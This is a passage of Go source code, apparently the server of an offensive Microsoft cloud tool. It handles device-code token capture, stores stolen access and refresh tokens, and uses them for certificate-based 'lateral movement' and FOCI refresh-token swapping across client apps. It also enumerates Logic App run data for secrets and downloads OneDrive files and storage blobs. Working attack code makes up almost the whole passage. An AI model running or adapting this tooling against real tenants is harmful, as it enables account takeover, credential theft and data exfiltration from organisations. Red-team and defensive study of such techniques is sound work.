		jsonError(w, "tenantId and clientId are required", http.StatusBadRequest)
		return
	}
	if req.Scope == "" {
		req.Scope = "https://graph.microsoft.com/.default offline_access"
	}

	endpoint := "https://login.microsoftonline.com/" + req.TenantID + "/oauth2/v2.0/devicecode"
	form := url.Values{"client_id": {req.ClientID}, "scope": {req.Scope}}
	resp, err := postWithRetry(endpoint, "application/x-www-form-urlencoded", form.Encode())
	if err != nil {
		// Transient network failure (TLS handshake timeout, connection
		// refused) is the common cause here — Microsoft's edge nodes
		// flap or a local proxy is in the way. Friendly hint up front,
		// raw error after for diagnosis.
		hint := "Couldn't reach login.microsoftonline.com. Check internet / VPN / proxy and retry."
		if strings.Contains(err.Error(), "TLS handshake") || strings.Contains(err.Error(), "i/o timeout") {
			hint = "Network timeout reaching login.microsoftonline.com. Retry; if it persists check VPN/proxy/firewall."
		}
		jsonError(w, hint+" ("+err.Error()+")", http.StatusBadGateway)
		return
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)

	var dc deviceCodeResponse
	if err := json.Unmarshal(body, &dc); err != nil {
		jsonError(w, "parse device code response: "+err.Error(), http.StatusBadGateway)
		return
	}
	if dc.Error != "" {
		jsonError(w, dc.Error+": "+dc.ErrorDesc, http.StatusBadGateway)
		return
	}

	sessionID := newRunID()
	interval := dc.Interval
	if interval < 5 {
		interval = 5
	}
	expiresIn := dc.ExpiresIn
	if expiresIn == 0 {
		expiresIn = 900
	}
	now := time.Now()
	sess := &dcSession{
		SessionID:       sessionID,
		Label:           "devicecode-" + sessionID[:6],
		UserCode:        dc.UserCode,
		VerificationURI: dc.VerificationURI,
		ClientID:        req.ClientID,
		TenantID:        req.TenantID,
		Scope:           req.Scope,
		StartedAt:       now,
		Deadline:        now.Add(time.Duration(expiresIn) * time.Second),
		Status:          "pending",
		resultCh:        make(chan dcResult, 1),
		cancelCh:        make(chan struct{}),
	}
	dcMu.Lock()
	dcSessions[sessionID] = sess
	dcMu.Unlock()

	go func() {
		defer func() {
			// Keep finished sessions around so the SessionsTable can show
			// their final state for a while; clean after 1 hour.
			time.AfterFunc(time.Hour, func() {
				dcMu.Lock()
				delete(dcSessions, sessionID)
				dcMu.Unlock()
			})
		}()

		deadline := sess.Deadline
		tokenEndpoint := "https://login.microsoftonline.com/" + req.TenantID + "/oauth2/v2.0/token"

		for time.Now().Before(deadline) {
			select {
			case <-sess.cancelCh:
				sess.setStatus("cancelled", "cancelled by operator", "")
				sess.resultCh <- dcResult{err: "cancelled"}
				return
			case <-time.After(time.Duration(interval) * time.Second):
			}

			pollForm := url.Values{
				"grant_type":  {"urn:ietf:params:oauth:grant-type:device_code"},
				"client_id":   {req.ClientID},
				"device_code": {dc.DeviceCode},
			}
			pr, err := http.Post(tokenEndpoint, "application/x-www-form-urlencoded", strings.NewReader(pollForm.Encode())) //nolint:gosec
			if err != nil {
				continue
			}
			pb, _ := io.ReadAll(pr.Body)
			pr.Body.Close()

			var tr auth.TokenResponse
			if err := json.Unmarshal(pb, &tr); err != nil {
				continue
			}

			switch tr.Error {
			case "":
				if tr.AccessToken == "" {
					continue
				}
				expiresInSec := tr.ExpiresIn
				if expiresInSec == 0 {
					expiresInSec = 3600
				}
				entry := store.TokenEntry{
					Label:        auth.Label(tr.AccessToken),
					TenantID:     req.TenantID,
					ClientID:     req.ClientID,
					AccessToken:  tr.AccessToken,
					RefreshToken: tr.RefreshToken,
					ExpiresAt:    time.Now().Add(time.Duration(expiresInSec) * time.Second),
					Scopes:       req.Scope,
				}
				if saveErr := store.Save(entry); saveErr != nil {
					sess.setStatus("failed", "token acquired but save failed: "+saveErr.Error(), "")
					sess.resultCh <- dcResult{err: "token acquired but save failed: " + saveErr.Error()}
					return
				}
				sess.setStatus("approved", "", entry.ID)
				sess.resultCh <- dcResult{entry: &entry}
				return
			case "authorization_pending", "authorization_declined":
				if tr.Error == "authorization_declined" {
					sess.setStatus("failed", "authorization declined by user", "")
					sess.resultCh <- dcResult{err: "authorization declined by user"}
					return
				}
			case "slow_down":
				interval += 5
			default:
				sess.setStatus("failed", tr.Error+": "+tr.ErrorDesc, "")
				sess.resultCh <- dcResult{err: tr.Error + ": " + tr.ErrorDesc}
				return
			}
		}
		sess.setStatus("expired", "device code expired — user did not authenticate in time", "")
		sess.resultCh <- dcResult{err: "device code expired — user did not authenticate in time"}
	}()

	respondJSON(w, map[string]interface{}{
		"sessionId":       sessionID,
		"userCode":        dc.UserCode,
		"verificationUri": dc.VerificationURI,
		"message":         dc.Message,
		"expiresIn":       expiresIn,
	})
}

// handleDeviceCodeList: GET /api/devicecode/list. The session table polls
// this every 5s to refresh.
func handleDeviceCodeList(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	respondJSON(w, listDeviceCodeSessions())
}

// handleDeviceCodeByID: POST /api/devicecode/{id}/cancel. Signals the
// polling goroutine to abort.
func handleDeviceCodeByID(w http.ResponseWriter, r *http.Request) {
	path := strings.TrimPrefix(r.URL.Path, "/api/devicecode/")
	parts := strings.SplitN(path, "/", 2)
	id := parts[0]
	action := ""
	if len(parts) == 2 {
		action = parts[1]
	}
	if id == "" {
		jsonError(w, "missing session id", http.StatusBadRequest)
		return
	}
	if action != "cancel" {
		jsonError(w, "unknown action", http.StatusNotFound)
		return
	}
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	dcMu.Lock()
	sess, ok := dcSessions[id]
	dcMu.Unlock()
	if !ok {
		jsonError(w, "session not found", http.StatusNotFound)
		return
	}
	if sess.Status != "pending" {
		jsonError(w, "session already in terminal state: "+sess.Status, http.StatusConflict)
		return
	}
	// Best-effort signal — channel may already be drained / re-used.
	select {
	case sess.cancelCh <- struct{}{}:
	default:
	}
	respondJSON(w, map[string]string{"status": "cancel signalled"})
}

func handleDeviceCodeStream(w http.ResponseWriter, r *http.Request) {
	sessionID := strings.TrimPrefix(r.URL.Path, "/api/devicecode/stream/")
	if sessionID == "" {
		http.Error(w, "missing session id", http.StatusBadRequest)
		return
	}
	dcMu.Lock()
	sess, ok := dcSessions[sessionID]
	dcMu.Unlock()
	if !ok {
		http.Error(w, "session not found", http.StatusNotFound)
		return
	}

	w.Header().Set("Content-Type", "text/event-stream")
	w.Header().Set("Cache-Control", "no-cache")
	w.Header().Set("Connection", "keep-alive")
	w.Header().Set("X-Accel-Buffering", "no")
	flusher, ok := w.(http.Flusher)
	if !ok {
		http.Error(w, "streaming unsupported", http.StatusInternalServerError)
		return
	}

	ticker := time.NewTicker(4 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case res := <-sess.resultCh:
			if res.err != "" {
				payload, _ := json.Marshal(map[string]string{"error": res.err})
				fmt.Fprintf(w, "event: error\ndata: %s\n\n", payload)
			} else {
				payload, _ := json.Marshal(res.entry)
				fmt.Fprintf(w, "event: done\ndata: %s\n\n", payload)
			}
			flusher.Flush()
			return
		case <-ticker.C:
			fmt.Fprintf(w, ": heartbeat\n\n")
			flusher.Flush()
		case <-r.Context().Done():
			return
		}
	}
}

func handleOneDriveDownload(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	tokenID := r.URL.Query().Get("tokenId")
	itemID := r.URL.Query().Get("itemId")
	if tokenID == "" || itemID == "" {
		jsonError(w, "tokenId and itemId are required", http.StatusBadRequest)
		return
	}
	t, err := store.Get(tokenID)
	if err != nil {
		jsonError(w, "token not found: "+err.Error(), http.StatusBadRequest)
		return
	}

	graphURL := fmt.Sprintf("https://graph.microsoft.com/v1.0/me/drive/items/%s", itemID)
	req, _ := http.NewRequest(http.MethodGet, graphURL, nil)
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	req.Header.Set("Authorization", "Bearer "+at)
	req.Header.Set("Accept", "application/json")

	client := &http.Client{
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	resp, err := client.Do(req)
	if err != nil {
		jsonError(w, "graph request failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)

	if resp.StatusCode >= 400 {
		jsonError(w, fmt.Sprintf("graph error %d: %s", resp.StatusCode, string(body)), resp.StatusCode)
		return
	}

	var item struct {
		Name        string `json:"name"`
		DownloadURL string `json:"@microsoft.graph.downloadUrl"`
	}
	json.Unmarshal(body, &item) //nolint:errcheck

	if item.DownloadURL == "" {
		jsonError(w, "no download URL (item may be a folder)", http.StatusNotFound)
		return
	}
	http.Redirect(w, r, item.DownloadURL, http.StatusFound)
}

// ── Logic Apps ────────────────────────────────────────────────────────────────

type logicAppsListResponse struct {
	ID                  string   `json:"id"`
	Name                string   `json:"name"`
	Location            string   `json:"location"`
	State               string   `json:"state"`
	CreatedTime         string   `json:"createdTime"`
	ChangedTime         string   `json:"changedTime"`
	DesignerURL         string   `json:"designerUrl"`
	RunsURL             string   `json:"runsUrl"`
	TriggerTypes        []string `json:"triggerTypes"`
	HasPublicTrigger    bool     `json:"hasPublicTrigger"`
	ManagedIdentityType string   `json:"managedIdentityType,omitempty"`
}

func handleLogicAppsList(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}

	const armScope = "https://management.azure.com/.default"
	armToken, _, _, err := auth.Exchange(t.TenantID, t.ClientID, t.RefreshToken, armScope)
	if err != nil {
		jsonError(w, "ARM token exchange failed: "+err.Error(), http.StatusBadGateway)
		return
	}

	sub, err := arm.GetSubscription(armToken)
	if err != nil {
		jsonError(w, "subscription lookup failed: "+err.Error(), http.StatusBadGateway)
		return
	}

	apps, err := logicapps.List(armToken, sub.SubscriptionID)
	if err != nil {
		jsonError(w, "listing logic apps failed: "+err.Error(), http.StatusBadGateway)
		return
	}

	var results []logicAppsListResponse
	for _, a := range apps {
		var miType string
		if a.Identity != nil {
			miType = a.Identity.Type
		}
		results = append(results, logicAppsListResponse{
			ID:                  a.ID,
			Name:                a.Name,
			Location:            a.Location,
			State:               a.Properties.State,
			CreatedTime:         a.Properties.CreatedTime,
			ChangedTime:         a.Properties.ChangedTime,
			DesignerURL:         logicapps.DesignerURL(a.ID),
			RunsURL:             logicapps.RunHistoryURL(a.ID),
			TriggerTypes:        a.TriggerNames(),
			HasPublicTrigger:    a.HasPublicTrigger(),
			ManagedIdentityType: miType,
		})
	}
	respondJSON(w, results)
}

type logicAppsRunResponse struct {
	ID        string `json:"id"`
	Name      string `json:"name"`
	Status    string `json:"status"`
	StartTime string `json:"startTime"`
	EndTime   string `json:"endTime"`
	Trigger   string `json:"trigger"`
}

func handleLogicAppsRuns(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		TokenID    string `json:"tokenId"`
		ResourceID string `json:"resourceId"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		jsonError(w, "invalid JSON body", http.StatusBadRequest)
		return
	}
	if req.TokenID == "" || req.ResourceID == "" {
		jsonError(w, "tokenId and resourceId are required", http.StatusBadRequest)
		return
	}

	t, err := store.Get(req.TokenID)
	if err != nil {
		jsonError(w, "token not found: "+err.Error(), http.StatusBadRequest)
		return
	}

	const armScope = "https://management.azure.com/.default"
	armToken, _, _, err := auth.Exchange(t.TenantID, t.ClientID, t.RefreshToken, armScope)
	if err != nil {
		jsonError(w, "ARM token exchange failed: "+err.Error(), http.StatusBadGateway)
		return
	}

	appRuns, err := logicapps.ListRuns(armToken, req.ResourceID, 25)
	if err != nil {
		jsonError(w, "listing runs failed: "+err.Error(), http.StatusBadGateway)
		return
	}

	var results []logicAppsRunResponse
	for _, run := range appRuns {
		results = append(results, logicAppsRunResponse{
			ID:        run.ID,
			Name:      run.Name,
			Status:    run.Properties.Status,
			StartTime: run.Properties.StartTime,
			EndTime:   run.Properties.EndTime,
			Trigger:   run.Properties.Trigger.Name,
		})
	}
	respondJSON(w, results)
}

type logicAppsActionResponse struct {
	Name              string              `json:"name"`
	Status            string              `json:"status"`
	Code              string              `json:"code"`
	StartTime         string              `json:"startTime"`
	EndTime           string              `json:"endTime"`
	Inputs            string              `json:"inputs"`
	Outputs           string              `json:"outputs"`
	SensitiveFindings []logicapps.Finding `json:"sensitiveFindings"`
}

func handleLogicAppsActions(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		TokenID       string `json:"tokenId"`
		RunResourceID string `json:"runResourceId"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		jsonError(w, "invalid JSON body", http.StatusBadRequest)
		return
	}
	if req.TokenID == "" || req.RunResourceID == "" {
		jsonError(w, "tokenId and runResourceId are required", http.StatusBadRequest)
		return
	}

	t, err := store.Get(req.TokenID)
	if err != nil {
		jsonError(w, "token not found: "+err.Error(), http.StatusBadRequest)
		return
	}

	const armScope = "https://management.azure.com/.default"
	armToken, _, _, err := auth.Exchange(t.TenantID, t.ClientID, t.RefreshToken, armScope)
	if err != nil {
		jsonError(w, "ARM token exchange failed: "+err.Error(), http.StatusBadGateway)
		return
	}

	actions, err := logicapps.ListRunActions(armToken, req.RunResourceID)
	if err != nil {
		jsonError(w, "listing actions failed: "+err.Error(), http.StatusBadGateway)
		return
	}

	var results []logicAppsActionResponse
	for _, a := range actions {
		inputs, _ := logicapps.FetchContentLink(a.Properties.InputsLink.URI)
		outputs, _ := logicapps.FetchContentLink(a.Properties.OutputsLink.URI)

		var findings []logicapps.Finding
		findings = append(findings, logicapps.ScanForSensitiveData(inputs)...)
		findings = append(findings, logicapps.ScanForSensitiveData(outputs)...)

		results = append(results, logicAppsActionResponse{
			Name:              a.Name,
			Status:            a.Properties.Status,
			Code:              a.Properties.Code,
			StartTime:         a.Properties.StartTime,
			EndTime:           a.Properties.EndTime,
			Inputs:            inputs,
			Outputs:           outputs,
			SensitiveFindings: findings,
		})
	}
	respondJSON(w, results)
}

// ── Lateral movement: cert auth ──────────────────────────────────────────────

func handleCertAuth(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if err := r.ParseMultipartForm(5 << 20); err != nil {
		jsonError(w, "form parse error: "+err.Error(), http.StatusBadRequest)
		return
	}
	file, _, err := r.FormFile("pfxFile")
	if err != nil {
		jsonError(w, "pfxFile upload is required: "+err.Error(), http.StatusBadRequest)
		return
	}
	defer file.Close()
	pfxData, err := io.ReadAll(file)
	if err != nil {
		jsonError(w, "reading PFX data: "+err.Error(), http.StatusBadRequest)
		return
	}

	password := r.FormValue("pfxPassword")
	clientID := r.FormValue("clientId")
	tenantID := r.FormValue("tenantId")
	scope := r.FormValue("scope")
	label := r.FormValue("label")

	if clientID == "" || tenantID == "" || scope == "" {
		jsonError(w, "clientId, tenantId, and scope are required", http.StatusBadRequest)
		return
	}

	at, rt, exp, err := auth.ExchangePFXForToken(pfxData, password, tenantID, clientID, scope)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}

	if label == "" {
		label = "cert:" + auth.Label(at)
	}
	entry := store.TokenEntry{
		Label:        label,
		TenantID:     tenantID,
		ClientID:     clientID,
		AccessToken:  at,
		RefreshToken: rt,
		ExpiresAt:    time.Now().Add(time.Duration(exp) * time.Second),
		Scopes:       scope,
	}
	if err := store.Save(entry); err != nil {
		jsonError(w, "failed to save token: "+err.Error(), http.StatusInternalServerError)
		return
	}

	respondJSON(w, map[string]interface{}{
		"accessToken": at,
		"expiresIn":   exp,
		"label":       label,
	})
}

// ── FOCI exchange ─────────────────────────────────────────────────────────────

func handleFOCIExchange(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		TokenID  string `json:"tokenId"`
		ClientID string `json:"clientId"`
		Scope    string `json:"scope"`
		Label    string `json:"label"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		jsonError(w, "invalid JSON body", http.StatusBadRequest)
		return
	}
	if req.TokenID == "" || req.ClientID == "" || req.Scope == "" {
		jsonError(w, "tokenId, clientId, and scope are required", http.StatusBadRequest)
		return
	}

	src, err := store.Get(req.TokenID)
	if err != nil {
		jsonError(w, "source token not found: "+err.Error(), http.StatusBadRequest)
		return
	}
	if src.RefreshToken == "" {
		jsonError(w, "selected token has no refresh token", http.StatusBadRequest)
		return
	}

	at, rt, exp, err := auth.Exchange(src.TenantID, req.ClientID, src.RefreshToken, req.Scope)
	if err != nil {
		msg := err.Error()
		// AADSTS70000 / invalid_grant on a FOCI exchange almost always means
		// the source identity never consented to the target resource on any
		// FOCI app in this session. FOCI can swap *clients* freely, but the
		// user must have at least one prior consent for the target scope
		// (e.g. an Outlook-only token can't be swapped to a Graph token
		// unless the user has consented to Graph at some earlier point).
		if strings.Contains(msg, "AADSTS70000") || strings.Contains(msg, "invalid_grant") {
			hint := "The source token's identity hasn't consented to the requested resource. " +
				"FOCI can swap clients but not add new resource consents — re-acquire the source token with the target scope (e.g. add Graph .default to your device code request), then retry the exchange."
			jsonError(w, "token exchange failed: "+hint+" (underlying: "+msg+")", http.StatusBadGateway)
			return
		}
		jsonError(w, "token exchange failed: "+msg, http.StatusBadGateway)
		return
	}

	label := req.Label
	if label == "" {
		suffix := req.ClientID
		if len(suffix) > 8 {
			suffix = suffix[:8]
		}
		label = "FOCI:" + suffix
	}

	// Pre-generate the entry ID so we can return it in the response —
	// the UI's "Set Active" button on the FOCI result card needs it to
	// target the new token without re-fetching the whole list.
	entry := store.TokenEntry{
		ID:           newRunID(),
		Label:        label,
		TenantID:     src.TenantID,
		ClientID:     req.ClientID,
		AccessToken:  at,
		RefreshToken: rt,
		ExpiresAt:    time.Now().Add(time.Duration(exp) * time.Second),
		Scopes:       req.Scope,
	}
	if err := store.Save(entry); err != nil {
		jsonError(w, "failed to save token: "+err.Error(), http.StatusInternalServerError)
		return
	}

	respondJSON(w, map[string]interface{}{
		"tokenId":     entry.ID,
		"accessToken": at,
		"expiresIn":   exp,
		"label":       label,
	})
}

// ── Storage Explorer ─────────────────────────────────────────────────────────

func handleBlobAccounts(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	const armScope = "https://management.azure.com/.default"
	armToken, _, _, err := auth.Exchange(t.TenantID, t.ClientID, t.RefreshToken, armScope)
	if err != nil {
		jsonError(w, "ARM token exchange failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	sub, err := arm.GetSubscription(armToken)
	if err != nil {
		jsonError(w, "subscription lookup failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	accounts, err := storage.ListAccounts(armToken, sub.SubscriptionID, "")
	if err != nil {
		jsonError(w, "listing storage accounts failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	type accountResp struct {
		storage.Account
		ResourceGroup  string `json:"resourceGroup"`
		SubscriptionID string `json:"subscriptionId"`
	}
	var results []accountResp
	for _, a := range accounts {
		results = append(results, accountResp{
			Account:        a,
			ResourceGroup:  arm.ResourceGroupFromID(a.ID),
			SubscriptionID: sub.SubscriptionID,
		})
	}
	respondJSON(w, results)
}

func handleBlobContainers(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		TokenID        string `json:"tokenId"`
		AccountName    string `json:"accountName"`
		ResourceGroup  string `json:"resourceGroup"`
		SubscriptionID string `json:"subscriptionId"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		jsonError(w, "invalid JSON body", http.StatusBadRequest)
		return
	}
	if req.TokenID == "" || req.AccountName == "" || req.ResourceGroup == "" || req.SubscriptionID == "" {
		jsonError(w, "tokenId, accountName, resourceGroup, and subscriptionId are required", http.StatusBadRequest)
		return
	}
	t, err := store.Get(req.TokenID)
	if err != nil {
		jsonError(w, "token not found: "+err.Error(), http.StatusBadRequest)
		return
	}
	const armScope = "https://management.azure.com/.default"
	armToken, _, _, err := auth.Exchange(t.TenantID, t.ClientID, t.RefreshToken, armScope)
	if err != nil {
		jsonError(w, "ARM token exchange failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	containers, err := storage.ListContainersViaARM(armToken, req.SubscriptionID, req.ResourceGroup, req.AccountName)
	if err != nil {
		jsonError(w, "listing containers failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, containers)
}

func handleBlobList(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		TokenID       string `json:"tokenId"`
		AccountName   string `json:"accountName"`
		ContainerName string `json:"containerName"`
		Prefix        string `json:"prefix"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		jsonError(w, "invalid JSON body", http.StatusBadRequest)
		return
	}
	if req.TokenID == "" || req.AccountName == "" || req.ContainerName == "" {
		jsonError(w, "tokenId, accountName, and containerName are required", http.StatusBadRequest)
		return
	}
	t, err := store.Get(req.TokenID)
	if err != nil {
		jsonError(w, "token not found: "+err.Error(), http.StatusBadRequest)
		return
	}
	const storageScope = "https://storage.azure.com/.default"
	storageToken, _, _, err := auth.Exchange(t.TenantID, t.ClientID, t.RefreshToken, storageScope)
	if err != nil {
		jsonError(w, "storage token exchange failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	blobs, prefixes, err := storage.ListBlobsHierarchical(storageToken, req.AccountName, req.ContainerName, req.Prefix)
	if err != nil {
		jsonError(w, "listing blobs failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, map[string]interface{}{
		"blobs":    blobs,
		"prefixes": prefixes,
	})
}

func handleBlobDownload(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	tokenID := r.URL.Query().Get("tokenId")
	account := r.URL.Query().Get("account")
	container := r.URL.Query().Get("container")
	blobName := r.URL.Query().Get("blob")
	if tokenID == "" || account == "" || container == "" || blobName == "" {
		jsonError(w, "tokenId, account, container, and blob are required", http.StatusBadRequest)
		return
	}
	t, err := store.Get(tokenID)
	if err != nil {
		jsonError(w, "token not found: "+err.Error(), http.StatusBadRequest)
		return
	}
	const storageScope = "https://storage.azure.com/.default"
	storageToken, _, _, err := auth.Exchange(t.TenantID, t.ClientID, t.RefreshToken, storageScope)
	if err != nil {
		jsonError(w, "storage token exchange failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	data, contentType, _, err := storage.DownloadBlob(storageToken, account, container, blobName)
	if err != nil {
		jsonError(w, "download failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	parts := strings.Split(blobName, "/")
	filename := parts[len(parts)-1]
	if contentType != "" {
		w.Header().Set("Content-Type", contentType)
	} else {
		w.Header().Set("Content-Type", "application/octet-stream")
	}
	w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename=%q`, filename))
	w.Header().Set("Content-Length", fmt.Sprintf("%d", len(data)))
	w.Write(data) //nolint:errcheck
}

func handleBlobView(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		TokenID       string `json:"tokenId"`
		AccountName   string `json:"accountName"`
		ContainerName string `json:"containerName"`
		BlobName      string `json:"blobName"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		jsonError(w, "invalid JSON body", http.StatusBadRequest)
		return
	}
	if req.TokenID == "" || req.AccountName == "" || req.ContainerName == "" || req.BlobName == "" {
		jsonError(w, "tokenId, accountName, containerName, and blobName are required", http.StatusBadRequest)
		return
	}
	t, err := store.Get(req.TokenID)
	if err != nil {
		jsonError(w, "token not found: "+err.Error(), http.StatusBadRequest)
		return
	}
	const storageScope = "https://storage.azure.com/.default"
	storageToken, _, _, err := auth.Exchange(t.TenantID, t.ClientID, t.RefreshToken, storageScope)
	if err != nil {
		jsonError(w, "storage token exchange failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	data, contentType, totalSize, err := storage.DownloadBlob(storageToken, req.AccountName, req.ContainerName, req.BlobName)
	if err != nil {
		jsonError(w, "download failed: "+err.Error(), http.StatusBadGateway)
		return
	}
	const maxView = 1 << 20
	truncated := false
	if len(data) > maxView {
		data = data[:maxView]
		truncated = true
	}
	respondJSON(w, map[string]interface{}{
		"content":     string(data),
		"contentType": contentType,
		"truncated":   truncated,
		"size":        totalSize,
	})
}

// ── helpers ──────────────────────────────────────────────────────────────────

// postWithRetry runs an x-www-form-urlencoded POST with a bounded timeout
// and a single retry on transient network failures (TLS handshake timeout,
// connection reset, i/o timeout). Microsoft's login.microsoftonline.com
// edge nodes occasionally flap; a fresh handshake usually succeeds.
var loginClient = &http.Client{Timeout: 30 * time.Second}

func postWithRetry(endpoint, contentType, body string) (*http.Response, error) {
	var lastErr error
	for attempt := 1; attempt <= 2; attempt++ {
		resp, err := loginClient.Post(endpoint, contentType, strings.NewReader(body))
		if err == nil {
			return resp, nil
		}
		lastErr = err
		msg := err.Error()
		if attempt == 1 && (strings.Contains(msg, "TLS handshake") ||
			strings.Contains(msg, "i/o timeout") ||
			strings.Contains(msg, "connection reset")) {
			// Retry exactly once on transient failures.
			continue
		}
		break
	}
	return nil, lastErr
}

func newRunID() string {
	b := make([]byte, 8)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)
}

func openURL(target string) {
	var cmd *exec.Cmd
	switch runtime.GOOS {
	case "windows":
		cmd = exec.Command("rundll32", "url.dll,FileProtocolHandler", target)
	case "darwin":
		cmd = exec.Command("open", target)
	default:
		cmd = exec.Command("xdg-open", target)
	}
	cmd.Start() //nolint:errcheck
}

func jsonError(w http.ResponseWriter, msg string, code int) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	json.NewEncoder(w).Encode(map[string]string{"error": msg}) //nolint:errcheck
}

func respondJSON(w http.ResponseWriter, v interface{}) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(v) //nolint:errcheck
}
